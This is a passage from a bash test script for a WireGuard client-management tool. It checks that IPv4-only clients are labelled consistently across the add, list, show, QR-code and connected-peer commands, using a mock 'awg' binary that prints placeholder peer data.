  REAL_AWG="$MOCK_AWG" "$ENTRYPOINT_BIN" >/dev/null

add_dual_out=$(PIAWG_DIR="$V4TAG_DIR" "$PIAWG_BIN" -a dualclient -y)
add_v4_out=$(PIAWG_DIR="$V4TAG_DIR" "$PIAWG_BIN" -a routerv4 -ipv4 -y)
! echo "$add_dual_out" | grep -q "IPv4 only" || fail "dual-stack -a unexpectedly showed 'IPv4 only'"
echo "$add_v4_out" | grep -q "IPv4 only" || fail "-a -ipv4 missing 'IPv4 only' indicator (got: $add_v4_out)"

# -l shows '(IPv4 only)' for IPv4-only client and omits it for dual-stack client
list_v4_out=$(PIAWG_DIR="$V4TAG_DIR" "$PIAWG_BIN" -l)
echo "$list_v4_out" | grep -q "routerv4 (IPv4 only)" || fail "-l missing 'routerv4 (IPv4 only)' (got: $list_v4_out)"
! echo "$list_v4_out" | grep -q "dualclient (IPv4 only)" || fail "-l falsely labeled dualclient as IPv4 only"

# -s shows '(IPv4 only)' only for IPv4-only client
show_dual_out=$(PIAWG_DIR="$V4TAG_DIR" "$PIAWG_BIN" -s dualclient)
show_v4_out=$(PIAWG_DIR="$V4TAG_DIR" "$PIAWG_BIN" -s routerv4)
! echo "$show_dual_out" | grep -q "IPv4 only" || fail "-s dualclient unexpectedly showed 'IPv4 only'"
echo "$show_v4_out" | grep -q "Config for routerv4 (IPv4 only)" || fail "-s routerv4 missing '(IPv4 only)' (got: $show_v4_out)"

# -qr shows '(IPv4 only)' only for IPv4-only client
qr_dual_out=$(PATH="$V4TAG_BIN:$PATH" PIAWG_DIR="$V4TAG_DIR" "$PIAWG_BIN" -qr dualclient)
qr_v4_out=$(PATH="$V4TAG_BIN:$PATH" PIAWG_DIR="$V4TAG_DIR" "$PIAWG_BIN" -qr routerv4)
! echo "$qr_dual_out" | grep -q "IPv4 only" || fail "-qr dualclient unexpectedly showed 'IPv4 only'"
echo "$qr_v4_out" | grep -q "Showing QR code for routerv4 (IPv4 only)" || fail "-qr routerv4 missing '(IPv4 only)' (got: $qr_v4_out)"

# -c shows '(IPv4 only)' only for IPv4-only connected peer
dual_pub=$(cat "$V4TAG_DIR/keys/dualclient_pub")
v4_pub=$(cat "$V4TAG_DIR/keys/routerv4_pub")
V4TAG_AWG="$V4TAG_BIN/mock_awg_c"
cat > "$V4TAG_AWG" << EOF
#!/bin/bash
if [[ "\${1:-}" == "show" ]]; then
  printf 'SERVER_PRIV\tSERVER_PUB\t443\toff\n'
  printf '%s\t(none)\t1.2.3.4:51820\t10.8.1.2/32,fd00:10:8:1::2/128\t1700000000\t1024\t2048\t25\n' "$dual_pub"
  printf '%s\t(none)\t1.2.3.5:51821\t10.8.1.3/32\t1700000000\t512\t1024\t25\n' "$v4_pub"
  exit 0
fi
exec "$MOCK_AWG" "\$@"
EOF
chmod +x "$V4TAG_AWG"
conn_v4_out=$(PIAWG_DIR="$V4TAG_DIR" REAL_AWG="$V4TAG_AWG" "$PIAWG_BIN" -c)
echo "$conn_v4_out" | grep -q "routerv4 (IPv4 only)" || fail "-c missing 'routerv4 (IPv4 only)' (got: $conn_v4_out)"
! echo "$conn_v4_out" | grep -q "dualclient (IPv4 only)" || fail "-c falsely labeled dualclient as IPv4 only"

# Disabled IPv4-only client also keeps '(IPv4 only)' in -l and -c disabled sections
PIAWG_DIR="$V4TAG_DIR" "$PIAWG_BIN" -off routerv4 -y >/dev/null
list_dis_out=$(PIAWG_DIR="$V4TAG_DIR" "$PIAWG_BIN" -l)
echo "$list_dis_out" | grep -q "^routerv4 (IPv4 only)$" || fail "-l disabled section missing 'routerv4 (IPv4 only)'"
conn_dis_out=$(PIAWG_DIR="$V4TAG_DIR" REAL_AWG="$V4TAG_AWG" "$PIAWG_BIN" -c)
echo "$conn_dis_out" | grep -q "^routerv4 (IPv4 only)$" || fail "-c disabled section missing 'routerv4 (IPv4 only)'"
pass "'IPv4 only' label shown consistently across -a, -l, -c, -s, -qr & disabled lists (omitted for dual-stack)"

echo ""
echo "ALL DOCKER TESTS PASSED!"
